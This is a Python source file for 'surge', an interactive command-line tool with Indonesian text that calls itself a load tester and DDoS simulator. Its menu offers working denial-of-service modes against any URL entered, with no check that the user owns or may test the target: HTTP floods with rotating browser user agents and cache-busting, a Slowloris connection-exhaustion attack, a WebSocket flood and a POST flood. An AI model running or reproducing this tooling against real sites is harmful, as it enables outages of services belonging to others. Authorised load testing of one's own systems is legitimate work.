#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
surge — Interactive CLI load tester / DDoS simulator.

Pure stdlib (Python 3.9+). Cross-platform: Windows, Linux, macOS.
Jalankan:  python surge.py   →  muncul menu interaktif.
"""
from __future__ import annotations

import argparse
import asyncio
import csv
import json
import math
import os
import random
import ssl
import statistics
import sys
import time
from collections import Counter
from datetime import datetime
from urllib.parse import urlparse

# ============================================================ ANSI / warna
class C:
    RESET = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[31m"; GREEN = "\033[32m"; YELLOW = "\033[33m"
    BLUE = "\033[34m"; MAGENTA = "\033[35m"; CYAN = "\033[36m"; WHITE = "\033[37m"

    @classmethod
    def enable(cls):
        if os.name == "nt":
            try:
                import ctypes
                k = ctypes.windll.kernel32
                k.SetConsoleMode(k.GetStdHandle(-11), 7)
            except Exception:
                os.system("")


# ============================================================ konstanta
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Version/17.4 Mobile/15E148",
]

MODES = [
    {"no": 1, "label": "Quick Test", "desc": "beban ringan, cek baseline & kecepatan",
     "params": {"engine": "http", "users": 100, "duration": 20, "pattern": "constant"}},
    {"no": 2, "label": "Standard Load", "desc": "beban menengah untuk uji harian",
     "params": {"engine": "http", "users": 500, "duration": 60, "pattern": "constant"}},
    {"no": 3, "label": "Heavy Stress", "desc": "beban berat, cari titik server tumbang",
     "params": {"engine": "http", "users": 2000, "duration": 90, "pattern": "ramp"}},
    {"no": 4, "label": "Maximum Flood", "desc": "beban maksimum, bypass cache",
     "params": {"engine": "http", "users": 5000, "duration": 120, "pattern": "ramp",
                "cache_bust": True, "keep_alive": False}},
    {"no": 5, "label": "Slowloris", "desc": "habiskan koneksi server (slow headers)",
     "params": {"engine": "slow", "users": 3000, "duration": 90, "pattern": "constant",
                "header_delay": 0.3}},
    {"no": 6, "label": "WebSocket Flood", "desc": "flood protokol WebSocket",
     "params": {"engine": "ws", "users": 1500, "duration": 60, "pattern": "constant"}},
    {"no": 7, "label": "API / POST Flood", "desc": "uji endpoint API dengan body POST",
     "params": {"engine": "http", "users": 800, "duration": 60, "pattern": "constant",
                "method": "POST", "body": '{"q":"test","page":1}'}},
    {"no": 8, "label": "Custom", "desc": "atur sendiri semua parameter",
     "params": {"engine": "http", "users": 500, "duration": 60, "pattern": "constant"}},
]


def percentile(values, p):
    if not values:
        return 0.0
    s = sorted(values)
    k = (len(s) - 1) * p / 100.0
    lo, hi = math.floor(k), math.ceil(k)
    return s[int(k)] if lo == hi else s[lo] + (s[hi] - s[lo]) * (k - lo)


# ============================================================ statistik
class Stats:
    def __init__(self, csv_path=None):
        self.latencies = []
        self.status = Counter()
        self.errors = Counter()
        self.bytes_in = 0
        self.n = 0
        self.t0 = time.time()
        self._fh = self._writer = None
        if csv_path:
            self._fh = open(csv_path, "w", newline="", encoding="utf-8")
            self._writer = csv.writer(self._fh)
            self._writer.writerow(["waktu", "worker", "status",
                                   "latency_ms", "bytes", "error"])

    def record(self, worker, latency=None, status=None, error=None, size=0):
        self.n += 1
        if latency is not None:
            self.latencies.append(latency * 1000.0)
        if status is not None:
            self.status[status] += 1
        if error:
            self.errors[error] += 1
        self.bytes_in += size
        if self._writer:
            self._writer.writerow([datetime.now().strftime("%H:%M:%S"), worker,
                                   status if status is not None else "",
                                   round(latency * 1000, 2) if latency is not None else "",
                                   size, error or ""])

    def snapshot(self):
        return self.n, self.bytes_in

    def close(self):
        if self._fh:
            self._fh.close()

    def summary(self, elapsed):
        lat = self.latencies
        errs = sum(self.errors.values())
        ok = sum(c for code, c in self.status.items() if 200 <= code < 400)
        return {
            "durasi_s": round(elapsed, 2),
            "total_request": self.n,
            "rps_rata": round(self.n / max(elapsed, 0.001), 1),
            "sukses": ok, "error": errs,
            "success_rate_pct": round(ok / max(self.n, 1) * 100, 2),
            "latency_ms": {
                "avg": round(statistics.mean(lat), 1) if lat else 0,
                "p50": round(percentile(lat, 50), 1),
                "p90": round(percentile(lat, 90), 1),
                "p95": round(percentile(lat, 95), 1),
                "p99": round(percentile(lat, 99), 1),
                "max": round(max(lat), 1) if lat else 0,
            },
            "status_codes": dict(self.status),
            "error_types": dict(self.errors),
            "data_mib": round(self.bytes_in / 1048576, 2),
        }


# ============================================================ async HTTP client
class AsyncHTTP:
    def __init__(self, timeout=10.0, insecure=False):
        self.timeout = timeout
        self._ssl = ssl.create_default_context()
        if insecure:
            self._ssl.check_hostname = False
            self._ssl.verify_mode = ssl.CERT_NONE

    async def request(self, method, url, headers=None, body=None, keep_alive=True):
        p = urlparse(url)
        host = p.hostname
        port = p.port or (443 if p.scheme == "https" else 80)
        path = (p.path or "/") + (("?" + p.query) if p.query else "")
        t0 = time.perf_counter()
        reader = writer = None
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port,
                                        ssl=self._ssl if p.scheme == "https" else None,
                                        limit=65536),
                timeout=self.timeout)
            hdrs = dict(headers or {})
            hdrs.setdefault("User-Agent", random.choice(USER_AGENTS))
            hdrs.setdefault("Accept", "*/*")
            hdrs.setdefault("Host", host)
            hdrs["Connection"] = "keep-alive" if keep_alive else "close"
            if body:
                hdrs["Content-Length"] = str(len(body))
            lines = [f"{method} {path} HTTP/1.1"] + [f"{k}: {v}" for k, v in hdrs.items()]
            raw = ("\r\n".join(lines) + "\r\n\r\n").encode()
            if body:
                raw += body if isinstance(body, bytes) else body.encode()
            writer.write(raw)
            await writer.drain()

            head = await reader.readuntil(b"\r\n\r\n")
            hs = head.decode("latin-1", "replace")
            status = int(hs.split(" ")[1]) if len(hs.split()) > 1 else 0
            hdrl = {k.lower(): v for k, v in
                    (h.split(":", 1) for h in hs.split("\r\n")[1:] if ":" in h)}
            body_bytes = b""
            if hdrl.get("content-length"):
                body_bytes = await reader.readexactly(int(hdrl["content-length"]))
            elif "chunked" in hdrl.get("transfer-encoding", "").lower():
                while True:
                    line = await reader.readuntil(b"\r\n")
                    sz = int(line.strip().split(b";")[0], 16)
                    if sz == 0:
                        await reader.readuntil(b"\r\n"); break
                    body_bytes += await reader.readexactly(sz + 2)
            else:
                body_bytes = await reader.read()
            return {"status": status, "latency": time.perf_counter() - t0,
                    "size": len(body_bytes), "error": None}
        except Exception as exc:
            return {"status": None, "latency": time.perf_counter() - t0,
                    "size": 0, "error": type(exc).__name__}
        finally:
            if writer:
                try: writer.close()
                except Exception: pass


# ============================================================ worker engines
async def http_worker(args, stats, urls, stop, wid, client):
    body = args.body.encode() if args.body else None
    while not stop.is_set():
        url = random.choice(urls)
        if args.cache_bust:
            url += ("&" if "?" in url else "?") + f"cb={random.randint(1, 10**9)}"
        headers = {"User-Agent": random.choice(USER_AGENTS)}
        for item in args.headers or []:
            if ":" in item:
                k, v = item.split(":", 1); headers[k.strip()] = v.strip()
        r = await client.request(args.method, url, headers, body, args.keep_alive)
        if r["error"]:
            stats.record(wid, error=r["error"])
        else:
            stats.record(wid, latency=r["latency"], status=r["status"], size=r["size"])
        if args.delay:
            await asyncio.sleep(args.delay)


async def slow_worker(args, stats, urls, stop, wid, client):
    delay = args.header_delay
    while not stop.is_set():
        p = urlparse(random.choice(urls))
        host = p.hostname; port = p.port or (443 if p.scheme == "https" else 80)
        reader = writer = None
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port,
                                        ssl=client._ssl if p.scheme == "https" else None),
                timeout=args.timeout)
            t0 = time.perf_counter()
            headers = [f"{args.method} / HTTP/1.1",
                       f"Host: {args.host_header or host}",
                       f"User-Agent: {random.choice(USER_AGENTS)}",
                       "Accept: text/html,application/xhtml+xml,*/*;q=0.8",
                       "Accept-Language: id-ID,id;q=0.9,en;q=0.8",
                       "Connection: keep-alive", f"X-Surge-Worker: {wid}"]
            for i in range(random.randint(2, 6)):
                headers.append(f"X-Pad-{i}: {'a' * random.randint(8, 64)}")
            for h in headers:
                if stop.is_set(): break
                writer.write((h + "\r\n").encode()); await writer.drain()
                await asyncio.sleep(delay * random.uniform(0.5, 1.5))
            writer.write(b"\r\n"); await writer.drain()
            stats.record(wid, latency=time.perf_counter() - t0, status=200)
        except Exception as exc:
            stats.record(wid, error=type(exc).__name__)
        finally:
            if writer:
                try: writer.close()
                except Exception: pass
        if args.delay:
            await asyncio.sleep(args.delay)


async def ws_worker(args, stats, urls, stop, wid, client):
    import base64
    while not stop.is_set():
        p = urlparse(random.choice(urls))
        host = p.hostname; port = p.port or (443 if p.scheme == "https" else 80)
        path = p.path or "/"; key = base64.b64encode(os.urandom(16)).decode()
        reader = writer = None
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port,
                                        ssl=client._ssl if p.scheme == "https" else None),
                timeout=args.timeout)
            req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\n"
                   f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
                   f"Sec-WebSocket-Version: 13\r\n\r\n")
            writer.write(req.encode()); await writer.drain()
            head = await reader.readuntil(b"\r\n\r\n")
            status = int(head.decode("latin-1").split()[1])
            stats.record(wid, latency=0, status=status)
            for _ in range(random.randint(3, 8)):
                if stop.is_set(): break
                writer.write(bytes([0x89, 0x80]) + (6).to_bytes(1, "big") + b"\x00" * 6)
                await writer.drain(); await asyncio.sleep(random.uniform(0.05, 0.3))
        except Exception as exc:
            stats.record(wid, error=type(exc).__name__)
        finally:
            if writer:
                try: writer.close()
                except Exception: pass
        if args.delay:
            await asyncio.sleep(args.delay)


# ============================================================ orchestrator
async def run_test(args):
    urls = expand_urls(args.urls, args.paths)
    stats = Stats(args.csv)
    stop = asyncio.Event()
    client = AsyncHTTP(args.timeout, args.insecure)
    worker_fn = {"http": http_worker, "slow": slow_worker, "ws": ws_worker}[args.engine]

    n = args.users
    print(f"\n  {C.CYAN}▶{C.RESET} Menjalankan tes {C.BOLD}{args.label}{C.RESET} "
          f"ke {C.WHITE}{urls[0]}{C.RESET}")
    print(f"  {C.DIM}Engine={args.engine}  users={n}  durasi={args.duration}s  "
          f"pola={args.pattern}{C.RESET}\n")

    # progress bar live
    async def progress():
        last = 0; t = time.time()
        while not stop.is_set():
            await asyncio.sleep(1)
            cur, b = stats.snapshot()
            rps = (cur - last) / max(time.time() - t, 0.001)
            el = time.time() - stats.t0
            elapsed_min = min(el / args.duration, 1.0)
            filled = int(elapsed_min * 28)
            bar = "█" * filled + "░" * (28 - filled)
            sys.stdout.write(f"\r  {C.MAGENTA}{bar}{C.RESET} {el:4.0f}s | "
                             f"{C.BOLD}{cur:>8}{C.RESET} req | "
                             f"{C.GREEN}{rps:>7.0f} req/s{C.RESET} | "
                             f"{b/1048576:6.1f} MiB   ")
            sys.stdout.flush()
            last, t = cur, time.time()

    stats.t0 = time.time()
    prog_task = asyncio.create_task(progress())

    # jalankan worker sesuai pola
    if args.pattern == "ramp":
        steps = max(5, int(args.duration / 5))
        running = []
        for i in range(steps + 1):
            cur = max(10, int(n * (0.2 + 0.8 * i / steps)))
            for _ in range(cur - len(running)):
                running.append(asyncio.create_task(
                    worker_fn(args, stats, urls, stop, len(running), client)))
            await asyncio.sleep(args.duration / steps)
        await asyncio.sleep(1)
    else:
        tasks = [asyncio.create_task(
            worker_fn(args, stats, urls, stop, w, client)) for w in range(n)]
        await asyncio.sleep(args.duration)

    stop.set()
    await asyncio.sleep(0.3)
    prog_task.cancel()
    try: await prog_task
    except asyncio.CancelledError: pass

    elapsed = time.time() - stats.t0
    print("\n" + "  " + "─" * 60)
    print_report(stats, elapsed, args)
    stats.close()
    if args.csv:
        print(f"  {C.DIM}Detail CSV: {args.csv}{C.RESET}")
    if args.json:
        with open(args.json, "w", encoding="utf-8") as f:
            json.dump(stats.summary(elapsed), f, indent=2, ensure_ascii=False)
        print(f"  {C.DIM}Ringkasan JSON: {args.json}{C.RESET}")


def expand_urls(raw_list, paths_csv):
    paths = [x.strip() for x in paths_csv.split(",") if x.strip()] or ["/"]
    out = []
    for r in raw_list:
        if not r.startswith(("http://", "https://")):
            r = "https://" + r
        b = urlparse(r)
        for path in paths:
            out.append(f"{b.scheme}://{b.netloc}" +
                       (path if path.startswith("/") else "/" + path))
    return out or ["https://example.com/"]


# ============================================================ laporan
def print_report(stats, elapsed, args):
    s = stats.summary(elapsed)
    lat = s["latency_ms"]
    bar = "═" * 64
    print(f"  {C.BOLD}{bar}{C.RESET}")
    print(f"   {C.CYAN}SURGE — LAPORAN TES{C.RESET}")
    print(f"  {C.BOLD}{bar}{C.RESET}")
    print(f"   Mode        : {args.label}")
    print(f"   Target      : {args.urls[0] if args.urls else '-'}")
    print(f"   Engine      : {args.engine}   Pola: {args.pattern}")
    print(f"   Durasi      : {s['durasi_s']} s")
    print(f"   Total req   : {C.BOLD}{s['total_request']}{C.RESET}")
    print(f"   Throughput  : {C.GREEN}{s['rps_rata']} req/s{C.RESET} (rata-rata)")
    rate_color = C.GREEN if s['success_rate_pct'] >= 90 else (C.YELLOW if s['success_rate_pct'] >= 70 else C.RED)
    print(f"   Sukses      : {s['sukses']}  {rate_color}({s['success_rate_pct']} %){C.RESET}")
    print(f"   Error       : {s['error']}")
    print(f"   Latency     : avg {lat['avg']} | p50 {lat['p50']} | p90 {lat['p90']} | "
          f"p95 {lat['p95']} | p99 {lat['p99']} | max {lat['max']} ms")
    print(f"   Data masuk  : {s['data_mib']} MiB")
    if s["status_codes"]:
        print(f"   {C.DIM}Status code:{C.RESET}")
        for code, cnt in sorted(s["status_codes"].items(), key=lambda x: -x[1])[:8]:
            col = C.GREEN if 200 <= code < 400 else (C.YELLOW if code < 500 else C.RED)
            print(f"     {col}{code:>4}{C.RESET}  {cnt:>7}")
    if s["error_types"]:
        print(f"   {C.DIM}Error type:{C.RESET}")
        for name, cnt in sorted(s["error_types"].items(), key=lambda x: -x[1])[:8]:
            print(f"     {C.RED}{name:<22}{C.RESET} {cnt:>7}")
    print(f"  {C.BOLD}{bar}{C.RESET}")


# ============================================================ menu interaktif
def banner():
    C.enable()
    print(f"""{C.CYAN}{C.BOLD}
   ███████╗██╗   ██╗██████╗ ██╗  ██╗███████╗
   ██╔════╝██║   ██║██╔══██╗██║  ██║██╔════╝
   ███████╗██║   ██║██████╔╝███████║█████╗  
   ╚════██║██║   ██║██╔══██╗██╔══██║██╔══╝  
   ███████║╚██████╔╝██║  ██║██║  ██║███████╗
   ╚══════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝{C.RESET}
   {C.DIM}Interactive Load Tester & DDoS Simulator  •  v1.0{C.RESET}
   {C.DIM}Cross-platform: Windows / Linux / macOS  •  Pure stdlib{C.RESET}
""")


def ask_target():
    while True:
        raw = input(f"  {C.CYAN}Target URL{C.RESET} (contoh: https://situsanda.com): ").strip()
        if not raw:
            print(f"  {C.RED}⚠ Target tidak boleh kosong.{C.RESET}"); continue
        if not raw.startswith(("http://", "https://")):
            raw = "https://" + raw
        p = urlparse(raw)
        if not p.hostname:
            print(f"  {C.RED}⚠ URL tidak valid. Coba lagi.{C.RESET}"); continue
        return raw


def ask_params(mode):
    """Untuk mode Custom: tanya parameter satu per satu dengan default."""
    p = dict(mode["params"])
    print(f"\n  {C.DIM}Tekan Enter untuk pakai default dalam [kurung siku].{C.RESET}")
    p["users"] = ask_int("  Jumlah virtual users", p["users"], 1, 100000)
    p["duration"] = ask_int("  Durasi tes (detik)", p["duration"], 1, 86400)
    eng = ask_choice("  Engine", ["http", "slow", "ws"], p["engine"])
    p["engine"] = eng
    p["pattern"] = ask_choice("  Pola beban", ["constant", "ramp", "burst", "spike"], p["pattern"])
    if p["engine"] == "slow":
        p["header_delay"] = ask_float("  Jeda antar header (detik)", p.get("header_delay", 0.3), 0.05, 5.0)
    method = ask_choice("  HTTP method", ["GET", "POST", "PUT", "HEAD"], p.get("method", "GET"))
    p["method"] = method
    if method in ("POST", "PUT"):
        p["body"] = input(f"  Body (Enter = kosong): ").strip() or None
    return p


def ask_int(prompt, default, lo, hi):
    while True:
        raw = input(f"  {prompt} [{default}]: ").strip()
        if not raw:
            return default
        try:
            v = int(raw)
            if lo <= v <= hi:
                return v
            print(f"  {C.RED}⚠ Harus {lo}–{hi}.{C.RESET}")
        except ValueError:
            print(f"  {C.RED}⚠ Masukkan angka.{C.RESET}")


def ask_float(prompt, default, lo, hi):
    while True:
        raw = input(f"  {prompt} [{default}]: ").strip()
        if not raw:
            return default
        try:
            v = float(raw)
            if lo <= v <= hi:
                return v
            print(f"  {C.RED}⚠ Harus {lo}–{hi}.{C.RESET}")
        except ValueError:
            print(f"  {C.RED}⚠ Masukkan angka.{C.RESET}")


def ask_choice(prompt, options, default):
    print(f"  {prompt}: {', '.join(options)} [{default}]")
    while True:
        raw = input(f"  {prompt} [{default}]: ").strip().lower()
        if not raw:
            return default
        if raw in options:
            return raw
        print(f"  {C.RED}⚠ Pilih salah satu: {', '.join(options)}{C.RESET}")


def show_menu():
    print(f"  {C.BOLD}Pilih mode tes:{C.RESET}\n")
    for m in MODES:
        print(f"   {C.CYAN}[{m['no']}]{C.RESET} {C.BOLD}{m['label']:<16}{C.RESET} {C.DIM}— {m['desc']}{C.RESET}")
    print(f"   {C.CYAN}[0]{C.RESET} {C.BOLD}{'Keluar':<16}{C.RESET}")
    print()


def build_args(mode, params, target, save_csv, save_json):
    p = dict(params)
    args = argparse.Namespace(
        urls=[target], paths="", engine=p.get("engine", "http"),
        pattern=p.get("pattern", "constant"), users=p.get("users", 500),
        duration=p.get("duration", 60), delay=p.get("delay", 0.0),
        method=p.get("method", "GET"), body=p.get("body"),
        headers=p.get("headers"), host_header=p.get("host_header"),
        cache_bust=p.get("cache_bust", False), keep_alive=p.get("keep_alive", True),
        header_delay=p.get("header_delay", 0.3),
        timeout=p.get("timeout", 10.0), insecure=p.get("insecure", False),
        csv=save_csv, json=save_json, label=mode["label"],
    )
    return args


def main():
    banner()
    save_csv = input(f"  Simpan detail CSV? (y/N): ").strip().lower() == "y"
    save_json = input(f"  Simpan ringkasan JSON? (y/N): ").strip().lower() == "y"
    csv_path = "surge_results.csv" if save_csv else None
    json_path = "surge_summary.json" if save_json else None

    while True:
        try:
            show_menu()
            choice = input(f"  {C.CYAN}Pilihan{C.RESET} [0-8]: ").strip()
            if choice == "0":
                print(f"\n  {C.GREEN}Sampai jumpa! 👋{C.RESET}\n"); break
            mode = next((m for m in MODES if str(m["no"]) == choice), None)
            if not mode:
                print(f"  {C.RED}⚠ Pilihan tidak valid. Coba lagi.{C.RESET}\n"); continue

            target = ask_target()
            if mode["label"] == "Custom":
                params = ask_params(mode)
            else:
                params = mode["params"]

            args = build_args(mode, params, target, csv_path, json_path)
            asyncio.run(run_test(args))

            again = input(f"\n  {C.CYAN}Tes lagi? (Y/n): {C.RESET}").strip().lower()
            if again in ("n", "no"):
                print(f"\n  {C.GREEN}Selesai. 👋{C.RESET}\n"); break
        except KeyboardInterrupt:
            print(f"\n\n  {C.YELLOW}Dihentikan (Ctrl+C). Kembali ke menu...{C.RESET}\n")
        except Exception as exc:
            print(f"\n  {C.RED}⚠ Error: {exc}{C.RESET}\n")


if __name__ == "__main__":
    if sys.platform == "win32":
        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {C.YELLOW}Keluar.{C.RESET}")
        sys.exit(0)